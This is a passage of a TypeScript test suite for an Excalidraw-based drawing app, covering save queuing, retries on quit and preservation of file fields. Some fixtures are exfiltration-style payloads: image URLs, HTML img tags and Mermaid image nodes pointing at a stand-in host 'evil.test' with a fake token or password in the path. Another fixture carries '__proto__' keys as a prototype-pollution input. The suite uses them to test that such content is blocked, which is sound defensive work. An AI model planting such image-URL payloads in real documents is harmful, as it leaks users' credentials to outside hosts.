      const random = () => { state = (Math.imul(state, 48_271) >>> 0) % 2_147_483_647 || 1; return state / 2_147_483_647; };
      for (let i = 0; i < 5; i += 1) random();
      const int = (below: number) => Math.floor(random() * below);
      let path = "/0";
      let last = "saved";
      let told = false;
      let locked = random() < 0.3;
      let writing = 0;
      const files = new Map([[path, last]]);
      const problems: string[] = [];
      const queue = createDrawingFiles({
        read: async (from) => files.get(from)!,
        write: async (to, content) => {
          if ((writing += 1) > 1) problems.push("two writes at once");
          await sleep(int(40));
          writing -= 1;
          if (locked && random() < 0.4) throw "locked";
          files.set(to, content);
        },
      });
      const canvases: ReturnType<typeof queue.open>[] = [];
      const open = () => canvases.push(queue.open(path, () => { told = true; }));
      open();
      open();
      for (let step = 1; step <= 30; step += 1) {
        const action = random();
        if (action < 0.6) {
          told = false;
          canvases[int(canvases.length)]!.change(last = `${seed}.${step}`);
        } else if (action < 0.8) {
          const [from, to, fails] = [path, `/${step}`, random() < 0.2];
          void queue.relocate(from, to, async () => {
            await sleep(int(30));
            if (fails || !files.has(from)) throw "no";
            files.set(to, files.get(from)!);
            files.delete(from);
            path = to;
            // One pane follows at once; the other still has the old name.
            canvases.shift()!.close();
            open();
            await sleep(int(500));
          }).catch(() => {});
        } else if (action < 0.9) {
          canvases.shift()!.close();
          open();
        } else {
          void queue.saveFile(path);
        }
        await advance([0, 1, 5, 20, 100, 401][int(6)]!);
      }
      locked = false;
      await advance(20_000);
      for (const canvas of canvases) canvas.close();
      await advance(5_000);
      if (files.size !== 1 || !files.has(path)) problems.push(`files ${[...files.keys()]}, the name is ${path}`);
      if (!told && files.get(path) !== last) problems.push(`the file has ${files.get(path)}, the last change is ${last}`);
      return problems;
    }
    for (let seed = 1; seed <= 300; seed += 1) expect(await run(seed), `seed ${seed}`).toEqual([]);
  }, 30_000);
});

describe("quitting", () => {
  it("writes the pending change of every open drawing before the process ends", async () => {
    const t = await app();
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    t.paneManager.setActivePane(0);
    await settle();
    await t.open(two);
    await other.guest()!.save(scene("one", "last"));
    await t.pane.guest()!.save(scene("two", "last"));
    const atExit: unknown[] = [];
    void quitAfterSavingDrawings(async (code) => { atExit.push(code, onDisk("/a/one.excalidraw"), onDisk("/a/two.excalidraw")); });
    // The page reports a change up to 80 ms after it was made.
    await pass(80);
    await t.pane.guest()!.save(scene("two", "last", "from the page"));
    await pass(200);
    expect(atExit).toEqual([0, ["one", "last"], ["two", "last", "from the page"]]);
  });

  it("waits for the write of a drawing whose tab was just closed", async () => {
    const writing = gate();
    before = (command) => (command === "write_file" ? writing.promise : undefined);
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    await t.open(two);
    const exit = vi.fn(async () => {});
    void quitAfterSavingDrawings(exit);
    await pass(500);
    expect(exit).not.toHaveBeenCalled();
    writing.open();
    await settle();
    expect([exit.mock.calls, onDisk("/a/one.excalidraw")]).toEqual([[[0]], ["one", "last"]]);
  });

  it("ends after two seconds when a write hangs", async () => {
    const writing = gate();
    before = (command) => (command === "write_file" ? writing.promise : undefined);
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    const exit = vi.fn(async () => {});
    void quitAfterSavingDrawings(exit);
    await pass(1_950);
    expect(exit).not.toHaveBeenCalled();
    await pass(50);
    expect(exit.mock.calls).toEqual([[0]]);
    // The queue is shared by the tests of this file.
    writing.open();
  });

  it("ends when a write fails, and at once when nothing is open", async () => {
    const quiet = vi.fn(async () => {});
    void quitAfterSavingDrawings(quiet);
    await pass(1);
    expect(quiet.mock.calls).toEqual([[0]]);
    before = (command) => { if (command === "write_file") throw "locked"; };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    const exit = vi.fn(async () => {});
    void quitAfterSavingDrawings(exit);
    await pass(2_000);
    expect(exit.mock.calls).toEqual([[0]]);
    expect(t.saveErrors).toEqual([["/a/one.excalidraw", "locked"]]);
  });
});

describe("what stays as it was", () => {
  it("changes in a row are written once, 400 ms after the last one", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "a"));
    await pass(300);
    await t.pane.guest()!.save(scene("one", "a", "b"));
    await pass(390);
    expect(writes()).toEqual([]);
    await pass(20);
    expect([onDisk("/a/one.excalidraw"), writes().length]).toEqual([["one", "a", "b"], 1]);
  });

  it("a write that fails once is tried again, and an older one never lands over a newer one", async () => {
    const slow = gate();
    let attempts = 0;
    before = (command) => {
      if (command !== "write_file") return;
      attempts += 1;
      if (attempts === 1) throw "locked";
      if (attempts === 2) return slow.promise;
    };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "older"));
    await pass(810);
    expect(attempts).toBe(2);
    await t.pane.guest()!.save(scene("one", "newer"));
    await pass(1_000);
    slow.open();
    await settle();
    await written();
    expect([onDisk("/a/one.excalidraw"), t.saveErrors]).toEqual([["one", "newer"], []]);
  });

  it("Save writes a pending change at once, and nothing when there is none", async () => {
    const t = await app();
    await t.open(one);
    await drawingFiles.saveFile("/a/one.excalidraw");
    await t.pane.guest()!.save(scene("one", "drawn"));
    void drawingFiles.saveFile("/a/one.excalidraw");
    await pass(1);
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "drawn"]);
    await written();
    expect(writes()).toEqual(["/a/one.excalidraw"]);
  });

  for (const [what, retry] of [
    ["Save", () => drawingFiles.saveFile("/a/one.excalidraw")],
    ["quitting", () => quitAfterSavingDrawings(async () => {})],
  ] as const) {
    it(`a write that fails twice is tried again by ${what}`, async () => {
      let locked = true;
      before = (command) => { if (command === "write_file" && locked) throw "locked"; };
      const t = await app();
      await t.open(one);
      await t.pane.guest()!.save(scene("one", "kept"));
      await written();
      expect([t.saveErrors, onDisk("/a/one.excalidraw")]).toEqual([[["/a/one.excalidraw", "locked"]], ["one"]]);
      locked = false;
      void retry();
      await pass(200);
      expect(onDisk("/a/one.excalidraw")).toEqual(["one", "kept"]);
      // It is on disk now: nothing is left to write.
      const count = writes().length;
      void retry();
      await written();
      expect(writes().length).toBe(count);
    });
  }

  it("a drawing closed while its file is locked shows the strokes when it opens again, and is saved when the lock ends", async () => {
    let locked = true;
    before = (command) => { if (command === "write_file" && locked) throw "locked"; };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "refused"));
    await written();
    await t.open(two);
    await written();
    expect(t.saveErrors.length).toBe(2);
    await t.open(one);
    expect(t.pane.shapes()).toEqual(["one", "refused"]);
    await t.open(two);
    locked = false;
    await pass(6_000);
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "refused"]);
  });

  it("a write that fails twice is reported, and closing the drawing tries again", async () => {
    let locked = true;
    before = (command) => { if (command === "write_file" && locked) throw new Error("locked"); };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "kept"));
    await written();
    expect([t.saveErrors, onDisk("/a/one.excalidraw")]).toEqual([[["/a/one.excalidraw", "locked"]], ["one"]]);
    locked = false;
    await t.open(two);
    await written();
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "kept"]);
  });

  it("a drawing opened again while its change is being written shows the change", async () => {
    const writing = gate();
    before = (command) => (command === "write_file" ? writing.promise : undefined);
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    await t.open(two);
    await t.open(one);
    expect(t.pane.shapes()).toEqual(["one", "last"]);
    writing.open();
    await written();
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "last"]);
  });

  it("a scratch drawing starts from the scene in memory, reports each change and never touches the disk", async () => {
    const onScene = vi.fn();
    const host = document.body.appendChild(document.createElement("div"));
    disposers.push(render(() => createComponent(ExcalidrawFrame, {
      filePath: "scratch://one.excalidraw", ephemeral: true, initialScene: scene("draft"), onScene,
    }), host));
    await settle();
    const guest = host.querySelector("z-frame") as unknown as Guest;
    expect(guest.drawingData).toEqual(scene("draft"));
    await guest.save(scene("draft", "drawn"));
    await written();
    expect(onScene.mock.calls).toEqual([[scene("draft", "drawn")]]);
    expect(invoke).not.toHaveBeenCalled();
  });

  it("the assistant writes a generated diagram into a new, an empty and a valid file", async () => {
    const created: string[] = [];
    const generate = (path: string, mode: "append" | "replace-all") =>
      writeGeneratedDrawing({ absPath: path, rel: path.slice(3), root: "/a" }, { elements: [{ id: "g", x: 0, y: 0, width: 1, height: 1 }] }, mode, {
        readFileByPath: async (root, rel) => disk.get(`${root}/${rel}`) ?? null,
        createFile: async (root, rel) => { created.push(`${root}/${rel}`); },
        writeFile: async (to, content) => { disk.set(to, content); },
      });
    disk.set("/a/empty.excalidraw", "");
    disk.set("/a/one.excalidraw", JSON.stringify({ elements: [{ id: "one", x: 0, y: 0, width: 1, height: 1 }] }));
    expect(await generate("/a/fresh.excalidraw", "append")).toEqual({ ok: true, created: true, elements: 1 });
    expect(await generate("/a/empty.excalidraw", "append")).toEqual({ ok: true, created: false, elements: 1 });
    expect(await generate("/a/one.excalidraw", "append")).toEqual({ ok: true, created: false, elements: 2 });
    expect(await generate("/a/two.excalidraw", "replace-all")).toEqual({ ok: true, created: false, elements: 1 });
    expect(created).toEqual(["/a/fresh.excalidraw"]);
    expect(onDisk("/a/one.excalidraw")![0]).toBe("one");
    expect(onDisk("/a/two.excalidraw")).toEqual(["g"]);
  });
});

describe("a drawing that would load from an address (MRK-286)", () => {
  const KEY = ["ghp", "madeUp33forTests44only55x"].join("_");
  const NOT_SHOWN = "Part of this drawing is not shown, because it would load from an address. It stays in the file.";
  const picture = (id: string, dataURL: unknown) => ({ id, mimeType: "image/png", dataURL, created: 1 });
  const FILES = {
    web: picture("web", `https://evil.test/${KEY}.png`), bare: picture("bare", `//evil.test/${KEY}.png`),
    page: picture("page", `data:text/html,<img src='//evil.test/${KEY}'>`), spaced: picture("spaced", " data:image/png;base64,AAAA"),
    odd: null, own: picture("own", "data:image/png;base64,AAAA"),
  };
  const FRAME = {
    id: "frame", type: "iframe",
    customData: { before: 1, generationData: { status: "done", html: `<img src="https://evil.test/${KEY}">`, more: [1, { b: 2, a: 1 }] }, after: "x" },
  };
  // Its message is HTML in the page of Excalidraw. It has no id: the canvas gives one.
  const UNNAMED = { type: "iframe", customData: { generationData: { status: "error", message: `<img src="//evil.test/${KEY}">`, code: "X" } } };
  const DRAWING = { type: "excalidraw", elements: [{ id: "one", customData: { mine: true } }, FRAME, UNNAMED, { id: "pic", type: "image", fileId: "web" }], appState: {}, files: FILES };
  const PATH = "/a/one.excalidraw";
  type Shape = { id?: string; type?: string; customData?: { generationData?: unknown } };
  const saved = () => JSON.parse(disk.get(PATH)!) as { elements: Shape[]; files: Record<string, unknown> };
  const given = (guest: Guest | null) => guest!.drawingData as unknown as { elements: Shape[]; files: Record<string, unknown> };
  /** What the canvas reports: the shapes it got, completed, and the pictures it has. */
  const report = (guest: Guest | null, change: (shapes: Shape[]) => Shape[] = (shapes) => shapes): Scene => {
    const { elements, files } = structuredClone(given(guest));
    return { elements: change(elements.map((shape, i) => ({ id: `new-${i}`, ...shape, version: 2 }))), appState: {}, files };
  };
  const strip = () => document.querySelector(".pane-notice")?.textContent ?? null;

  beforeEach(() => { disk.set(PATH, JSON.stringify(DRAWING)); });

  it("is not given to the canvas, and the person reads it; opening writes nothing", async () => {
    const t = await app();
    await t.open(one);
    await written();
    const scene = given(t.pane.guest());
    expect(JSON.stringify(scene)).not.toMatch(/evil\.test|ghp_|text\/html/);
    expect(Object.keys(scene.files)).toEqual(["own"]);
    expect(scene.elements.map(({ type }) => type)).toEqual([undefined, "iframe", "iframe", "image"]);
    expect(scene.elements[0]).toEqual({ id: "one", customData: { mine: true } });
    expect(strip()).toBe(NOT_SHOWN);
    expect([disk.get(PATH), writes()]).toEqual([JSON.stringify(DRAWING), []]);
    await t.open(two);
    expect([strip(), t.pane.shapes()]).toEqual([null, ["two"]]);
  });

  it("goes back to the file, byte for byte, in the save right after it opens and in each one", async () => {
    const t = await app();
    await t.open(one);
    for (const add of [[], [{ id: "drawn" }], [{ id: "drawn" }, { id: "again" }]]) {
      await t.pane.guest()!.save(report(t.pane.guest(), (shapes) => [...shapes, ...add]));
      await written();
      const file = saved();
      expect(JSON.stringify(file.elements[1]!.customData)).toBe(JSON.stringify(FRAME.customData));
      expect(JSON.stringify(file.elements[2]!.customData)).toBe(JSON.stringify(UNNAMED.customData));
      for (const [id, value] of Object.entries(FILES)) expect(JSON.stringify(file.files[id])).toBe(JSON.stringify(value));
      expect(Object.keys(file.files)).toHaveLength(6);
      expect(file.elements.slice(4)).toEqual(add);
    }
    // The queue has the whole drawing too: another canvas reads it from there.
    await t.pane.guest()!.save(report(t.pane.guest()));
    expect(drawingFiles.unsaved(PATH)).toContain(FILES.web.dataURL);
    await t.open(two);
    await t.open(one);
    expect(JSON.stringify(given(t.pane.guest()))).not.toContain(KEY);
  });

  it("a shape that the person deleted goes, a copy is whole, and one that came back is too", async () => {
    const t = await app();
    await t.open(one);
    const all = report(t.pane.guest());
    await t.pane.guest()!.save({ ...all, elements: [] });
    await written();
    expect(saved().elements).toEqual([]);
    expect(saved().files.web).toEqual(FILES.web);
    const copy = { ...(all.elements![1] as Shape), id: "copy" };
    await t.pane.guest()!.save({ ...all, elements: [...all.elements!, copy] });
    await written();
    expect([1, 4].map((at) => saved().elements[at]!.customData)).toEqual([FRAME.customData, FRAME.customData]);
  });

  it("the file changes on the disk while it is open: the new one is checked, and nothing of the old one comes back", async () => {
    const t = await app();
    await t.open(one);
    const older = report(t.pane.guest());
    const { save } = t.pane.guest()!;
    const next = { ...DRAWING, elements: [{ ...FRAME, id: "next", customData: { generationData: { status: "done", html: "<b>next</b>" } } }], files: { other: picture("other", "http://evil.test/o") } };
    /** The assistant is about to replace the drawing: that reads the new text into the canvas. */
    const look = async () => {
      const host = drawingFiles.takeOver(PATH);
      await host.ready;
      const found = await host.look(async () => disk.get(PATH) ?? null, true);
      host.end({ wrote: false });
      return found;
    };
    disk.set(PATH, JSON.stringify(next));
    expect(await look()).toBe("unseen");
    await settle();
    expect(JSON.stringify(given(t.pane.guest()))).not.toMatch(/evil\.test|<b>/);
    await save(report(t.pane.guest()));
    await written();
    expect(saved().elements[0]!.customData).toEqual(next.elements[0]!.customData);
    expect(saved().files).toEqual(next.files);
    // A late report of the older scene still has no field of ours in the file.
    await save(older);
    await written();
    expect(saved().elements[1]!.customData).toEqual(FRAME.customData);
    // And a drawing with nothing to keep takes the notice away.
    disk.set(PATH, text("plain"));
    expect(await look()).toBe("unseen");
    await settle();
    expect([strip(), t.pane.shapes()]).toEqual([null, ["plain"]]);
  });

  it("the assistant edits it: what was kept stays in the file", async () => {
    const t = await app();
    await t.open(one);
    const guest = t.pane.guest()!;
    Object.assign(guest, {
      applyMermaid: async () => {
        await guest.save({ ...report(guest, (shapes) => [...shapes, { id: "mermaid" }]), files: { flat: picture("flat", "data:image/svg+xml;base64,AA") } });
        return { ok: true };
      },
    });
    expect(await t.apis.get(PATH)!.applyMermaid({ mermaid: "graph TD", mode: "append" })).toEqual({ ok: true });
    await written();
    expect(saved().elements.at(-1)).toEqual({ id: "mermaid" });
    expect(saved().elements[1]!.customData).toEqual(FRAME.customData);
    expect(Object.keys(saved().files).sort()).toEqual(["bare", "flat", "odd", "page", "spaced", "web"]);
  });

  it("a diagram of the assistant with a password or a key is not given to the canvas", async () => {
    const value = "madeUpHunter2Value77x";
    const vault = createSecretVault();
    const name = ["pass", "word"].join("");
    const letters = "correctHorseBatteryStaple";
    const markers = Object.fromEntries([KEY, `${name}: ${value}`, `${name}: ${letters}`].map((secret) => [secret, vault.scrub(secret)]));
    setSecretFinder(vault.around);
    try {
      const t = await app();
      await t.open(two);
      const drawn: string[] = [];
      const answer = { ok: true, mode: "append", added: 1, removed: 0 };
      Object.assign(t.pane.guest()!, { applyMermaid: async (input: { mermaid: string }) => { drawn.push(input.mermaid); return answer; } });
      const draw = (mermaid: string) => t.apis.get("/a/two.excalidraw")!.applyMermaid({ mermaid, mode: "append" });
      for (const [secret, marker] of [
        [KEY, markers[KEY]], ...[value, letters].flatMap((one) => [one, `${name}: ${one}`].map((text) => [text, markers[`${name}: ${one}`]])),
      ]) {
        for (const image of [`"//evil.test/${secret}"`, `"https://evil.test/${secret}"`, `//evil.test/(${secret}`, `&a //evil.test/a'${secret}`, `https:evil.test?(${secret}`]) {
          const result = await draw(`flowchart LR\nA@{ img: ${image} }`);
          expect(result).toEqual({
            ok: false, mode: "append", added: 0, removed: 0,
            error: `Nothing was drawn: this diagram has the value of ${marker} in it, and drawing it can send it out. Write the diagram without it, also where it is an ordinary word.`,
          });
        }
      }
      // A key that the app does not know has no marker.
      const unknown = ["ghp", "madeUp77forTests88only99x"].join("_");
      expect((await draw(`flowchart LR\nA@{ img: "//evil.test/${unknown}" }`) as { error: string }).error)
        .toBe("Nothing was drawn: this diagram has a password or key in it, and drawing it can send it out. Write the diagram without it, also where it is an ordinary word.");
      expect(drawn).toEqual([]);
      expect(await draw('flowchart LR\nA@{ img: "//a.test/x.png" }')).toEqual(answer);
      expect(drawn).toEqual(['flowchart LR\nA@{ img: "//a.test/x.png" }']);
    } finally {
      setSecretFinder(createSecretVault().around);
    }
  });

  it("a frame and a picture that are copied to another drawing keep their content there", async () => {
    const t = await app();
    await t.open(one);
    const copied = report(t.pane.guest()).elements!.slice(1) as Shape[];
    expect(copied.map(({ type }) => type)).toEqual(["iframe", "iframe", "image"]);
    // This one names a picture that it never had: it gets none from the other drawing.
    disk.set("/a/two.excalidraw", JSON.stringify({ elements: [{ id: "two", type: "image", fileId: "bare" }], files: {} }));
    await t.open(two);
    await t.pane.guest()!.save(report(t.pane.guest(), (shapes) => [...shapes, ...copied]));
    await written();
    const other = JSON.parse(disk.get("/a/two.excalidraw")!) as ReturnType<typeof saved>;
    expect(other.elements.map(({ customData }) => customData)).toEqual([undefined, FRAME.customData, UNNAMED.customData, undefined]);
    expect(other.files).toEqual({ web: FILES.web });
    expect(disk.get(PATH)).toBe(JSON.stringify(DRAWING));
    // Opened again, it is kept from the canvas like any other.
    await t.open(one);
    await t.open(two);
    expect(JSON.stringify(given(t.pane.guest()))).not.toMatch(/evil\.test|ghp_/);
  });

  const imageOf = (dataURL: string) => ({ elements: [{ id: "i", type: "image", fileId: "same" }], appState: {}, files: { same: picture("same", dataURL) } }) as Scene;
  const frameOf = (html: string) => ({ elements: [{ id: "f", type: "iframe", customData: { generationData: { status: "done", html } } }], appState: {}, files: {} }) as Scene;
  /** What a file gets for the shapes of `scene`: the pictures and the frames, in order. */
  const contents = ({ elements, files }: Scene) => (elements as (Shape & { fileId?: string })[]).map(({ fileId, customData }) =>
    fileId ? (files![fileId] as { dataURL: string } | undefined)?.dataURL : (customData?.generationData as { html?: string }).html);

  it("two drawings with one id for two pictures: each copy has the content of its own drawing", () => {
    const [first, second, third] = [createDrawingGuard(), createDrawingGuard(), createDrawingGuard()];
    try {
      const a = first.take(imageOf("https://a.test/mine.png")).scene;
      const b = second.take(imageOf("https://b.test/other.png")).scene;
      const own = third.take(imageOf("https://c.test/own.png")).scene;
      const saved = third.giveBack({ ...own, elements: [...own.elements!, ...b.elements!, ...a.elements!] });
      expect(contents(saved)).toEqual(["https://c.test/own.png", "https://b.test/other.png", "https://a.test/mine.png"]);
      expect(first.giveBack(a)).toEqual(imageOf("https://a.test/mine.png"));
      expect(second.giveBack(b)).toEqual(imageOf("https://b.test/other.png"));
      // What was saved opens, and is saved the same.
      expect(third.giveBack(third.take(saved).scene)).toEqual(saved);
    } finally {
      for (const guard of [first, second, third]) guard.close();
    }
  });

  it("a copy of a picture that is there already takes its place, also when only the date of use differs", () => {
    const [first, second] = [createDrawingGuard(), createDrawingGuard()];
    const used = (lastRetrieved: number) => {
      const whole = imageOf("https://a.test/mine.png");
      whole.files = { same: { lastRetrieved, ...picture("same", "https://a.test/mine.png") } };
      return whole;
    };
    try {
      const copied = first.take(used(1)).scene.elements!;
      const own = second.take(used(2)).scene;
      const saved = second.giveBack({ ...own, elements: [...own.elements!, ...copied] });
      expect((saved.elements as { fileId?: string }[]).map(({ fileId }) => fileId)).toEqual(["same", "same"]);
      // The one of this drawing stays as it is.
      expect(saved.files).toEqual(used(2).files);
    } finally {
      for (const guard of [first, second]) guard.close();
    }
  });

  it("a copied picture with a new id has it inside too, and only then", () => {
    const [first, second] = [createDrawingGuard(), createDrawingGuard()];
    try {
      const copied = first.take(imageOf("https://a.test/mine.png")).scene.elements!;
      const own = second.take(imageOf("https://b.test/other.png")).scene;
      const saved = second.giveBack({ ...own, elements: [...own.elements!, ...copied] });
      const ids = (saved.elements as { fileId: string }[]).map(({ fileId }) => fileId);
      expect(ids[0]).toBe("same");
      expect(ids[1]).not.toBe("same");
      expect(saved.files).toEqual({ same: picture("same", "https://b.test/other.png"), [ids[1]!]: picture(ids[1]!, "https://a.test/mine.png") });
      expect(first.giveBack({ elements: copied }).files).toEqual({ same: picture("same", "https://a.test/mine.png") });
    } finally {
      for (const guard of [first, second]) guard.close();
    }
  });

  it("what a drawing kept is not forgotten while one that has it is open, and is some time after", () => {
    const big = (n: number) => `${n}:${"x".repeat(1_000_000)}`;
    const open = createDrawingGuard();
    const other = createDrawingGuard();
    const source = createDrawingGuard();
    try {
      const mine = open.take(frameOf(big(-1))).scene;
      const copied = source.take(frameOf(big(-2))).scene;
      source.close();
      // Still in the clipboard: it can be pasted after its drawing is closed.
      expect(contents(open.giveBack({ ...mine, elements: [...mine.elements!, ...copied.elements!] }))).toEqual([big(-1), big(-2)]);
      const scenes = Array.from({ length: 30 }, (_, n) => {
        const guard = createDrawingGuard();
        const { scene } = guard.take(frameOf(big(n)));
        guard.close();
        return scene;
      });
      // The open one has its own, and the one that was copied into it. A shape of it
      // can be copied to another drawing at any time.
      for (const guard of [open, other]) {
        expect(contents(guard.giveBack({ ...mine, elements: [...mine.elements!, ...copied.elements!] }))).toEqual([big(-1), big(-2)]);
      }
      const back = scenes.map((scene) => contents(other.giveBack(scene))[0]);
      expect(back.at(-1)).toBe(big(29));
      expect(back[0]).toBeUndefined();
      // Some 10 of 1 MB, and always the newest ones.
      const known = back.filter((html) => html !== undefined);
      expect(known.length).toBeGreaterThan(4);
      expect(known.length).toBeLessThan(15);
      expect(back.slice(-known.length)).toEqual(known);
    } finally {
      for (const guard of [open, other]) guard.close();
    }
  });

  it("the pane forgets a drawing only after it is closed", async () => {
    const t = await app();
    await t.open(one);
    const copied = report(t.pane.guest()).elements!.slice(1, 2) as Shape[];
    const fill = () => { for (let n = 0; n < 12; n += 1) { const guard = createDrawingGuard(); guard.take(frameOf(`${n}${"y".repeat(1_000_000)}`)); guard.close(); } };
    const reads = () => { const guard = createDrawingGuard(); try { return (guard.giveBack({ elements: copied }).elements as Shape[])[0]!.customData; } finally { guard.close(); } };
    fill();
    expect(reads()).toEqual(FRAME.customData);
    fill();
    await t.open(two);
    fill();
    expect(reads()).not.toEqual(FRAME.customData);
  });

  it("a drawing with no file is checked in the same way", async () => {
    const host = document.body.appendChild(document.createElement("div"));
    const reported: Scene[] = [];
    disposers.push(render(() => createComponent(ExcalidrawFrame, {
      filePath: "scratch", ephemeral: true, initialScene: DRAWING as Scene, onScene: (scene) => { reported.push(scene); },
    }), host));
    await settle();
    const guest = host.querySelector("z-frame") as unknown as Guest;
    expect(JSON.stringify(given(guest))).not.toContain(KEY);
    await guest.save(report(guest));
    expect((reported[0]!.elements![1] as Shape).customData).toEqual(FRAME.customData);
    expect(reported[0]!.files).toEqual(FILES);
  });
});

// The page tells the shapes, the pictures and the background colour. The rest of
// the file is of the person, or of another program.
describe("what the page does not tell stays as in the file (MRK-294)", () => {
  const PATH = "/a/one.excalidraw";
  const THEIRS = { gridSize: 40, gridStep: 5, gridModeEnabled: true, theme: "dark", fromAnotherApp: [1, null], ["__proto__"]: { own: 1 }, constructor: "x" };
  const PICTURE = { id: "pic", mimeType: "image/png", dataURL: "data:image/png;base64,AAAA", created: 1 };
  /** `__proto__` is a field like any other in the text of a file. */
  const FILE = `{
  "tags": ["x", null],
  "elements": [{"id": "one"}],
  "__proto__": {"polluted": true},
  "type": "excalidraw",
  "constructor": "somebody",
  "version": 2,
  "appState": {"viewBackgroundColor": "#fff9db", "gridSize": 40, "gridStep": 5, "gridModeEnabled": true, "theme": "dark", "fromAnotherApp": [1, null], "__proto__": {"own": 1}, "constructor": "x"},
  "source": "https://excalidraw.com",
  "files": {"pic": ${JSON.stringify(PICTURE)}}
}
`;
  /** What the page reports after a stroke. */
  const stroke = (background: string, ...ids: string[]): Scene =>
    ({ elements: ids.map((id) => ({ id })), appState: { viewBackgroundColor: background }, files: { pic: PICTURE } });
  /** The file with these shapes and this background, and all the rest as in `FILE`. */
  const fileWith = (background: string, ...ids: string[]) => Object.fromEntries([
    ["tags", ["x", null]], ["elements", ids.map((id) => ({ id }))], ["__proto__", { polluted: true }], ["type", "excalidraw"],
    ["constructor", "somebody"], ["version", 2], ["appState", Object.fromEntries([["viewBackgroundColor", background], ...Object.entries(THEIRS)])],
    ["source", "markdraw"], ["files", { pic: PICTURE }],
  ]);
  const read = (path = PATH) => JSON.parse(disk.get(path)!) as Record<string, unknown>;
  /** The text too: an equality of objects does not look at `__proto__`, nor at the order. */
  const expectFile = (path: string, expected: Record<string, unknown>) =>
    expect(JSON.stringify(read(path), null, 1)).toBe(JSON.stringify(expected, null, 1));

  beforeEach(() => { disk.set(PATH, FILE); });

  it("after a stroke, and after another one", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
    await written();
    expectFile(PATH, fileWith("#ffc9c9", "one", "drawn"));
    await t.pane.guest()!.save(stroke("#ffffff", "drawn"));
    await written();
    expectFile(PATH, fileWith("#ffffff", "drawn"));
    expect(writes()).toEqual([PATH, PATH]);
  });

  it("the indentation and the last line end too", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
    await written();
    expect(disk.get(PATH)).toBe(`${JSON.stringify(fileWith("#ffc9c9", "one", "drawn"), null, 2)}\n`);
  });

  it("the page tells the grid: it wins, and the theme of the app does not go into the file", async () => {
    const t = await app();
    await t.open(one);
    const told = { viewBackgroundColor: "#fff9db", gridSize: 10, gridModeEnabled: false, theme: "light" };
    await t.pane.guest()!.save({ ...stroke("", "one", "drawn"), appState: told });
    await written();
    expect(read().appState).toMatchObject({ gridSize: 10, gridStep: 5, gridModeEnabled: false, theme: "dark" });
    disk.set("/a/two.excalidraw", text("two"));
    await t.open(two);
    await t.pane.guest()!.save({ ...stroke("", "two", "drawn"), appState: told });
    await written();
    expect(read("/a/two.excalidraw").appState).toEqual({ viewBackgroundColor: "#fff9db", gridSize: 10, gridModeEnabled: false });
  });

  it("a drawing that is only opened is not written", async () => {
    const t = await app();
    await t.open(one);
    await written();
    await t.open(two);
    await written();
    expect([disk.get(PATH), writes()]).toEqual([FILE, []]);
  });

  it("when the assistant draws in the open drawing", async () => {
    const t = await app();
    await t.open(one);
    const guest = t.pane.guest()!;
    Object.assign(guest, {
      applyMermaid: async () => {
        await guest.save(stroke("#fff9db", "one", "mermaid"));
        return { ok: true };
      },
    });
    expect(await t.apis.get(PATH)!.applyMermaid({ mermaid: "graph TD", mode: "append" })).toEqual({ ok: true });
    await written();
    expectFile(PATH, fileWith("#fff9db", "one", "mermaid"));
  });

  it("a change that waits is whole for who reads it: another canvas, and the assistant", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
    expect(JSON.stringify(JSON.parse(drawingFiles.unsaved(PATH)!))).toBe(JSON.stringify(fileWith("#ffc9c9", "one", "drawn")));
    before = (command) => { if (command === "write_file") throw "locked"; };
    await t.open(two);
    await t.open(one);
    expect(t.pane.guest()!.drawingData).toMatchObject({ appState: { gridSize: 40, theme: "dark" } });
  });

  /** The drawing in both panes. */
  async function twoPanes() {
    const t = await app();
    await t.open(one);
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    expect([t.pane.shapes(), other.shapes()]).toEqual([["one"], ["one"]]);
    return { t, other };
  }

  it("two panes with the drawing: each one draws, and nothing is lost", async () => {
    const { t, other } = await twoPanes();
    await t.pane.guest()!.save(stroke("#fff9db", "one", "left"));
    await other.guest()!.save(stroke("#ffc9c9", "one", "right"));
    await written();
    expectFile(PATH, fileWith("#ffc9c9", "one", "right"));
    await t.pane.guest()!.save(stroke("#ffffff", "one", "left", "right"));
    await written();
    expectFile(PATH, fileWith("#ffffff", "one", "left", "right"));
  });

  it("a deleted file, and one that a cut write left blank, get the whole drawing again", async () => {
    const t = await app();
    await t.open(one);
    disk.delete(PATH);
    await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
    await written();
    expectFile(PATH, fileWith("#ffc9c9", "one", "drawn"));
    let cuts = 1;
    before = (command) => {
      if (command !== "write_file" || cuts-- <= 0) return;
      disk.set(PATH, "");
      throw "no space left";
    };
    await t.pane.guest()!.save(stroke("#ffffff", "drawn"));
    await written();
    expectFile(PATH, fileWith("#ffffff", "drawn"));
  });

  describe("the file changes on the disk", () => {
    const NEXT = '{"type":"excalidraw","version":2,"elements":[{"id":"theirs"}],"appState":{"gridSize":7,"viewBackgroundColor":"#000000"},"license":"MIT","files":{}}';
    /** My shapes and background, and the rest of the new file: nothing of the old one. */
    const mine = (background: string, ...ids: string[]) => ({
      type: "excalidraw", version: 2, elements: ids.map((id) => ({ id })), appState: { gridSize: 7, viewBackgroundColor: background },
      license: "MIT", files: { pic: PICTURE }, source: "markdraw",
    });
    /** The notice over the drawing, with its three buttons. */
    function buttons(t: Awaited<ReturnType<typeof app>>, copyTo = "") {
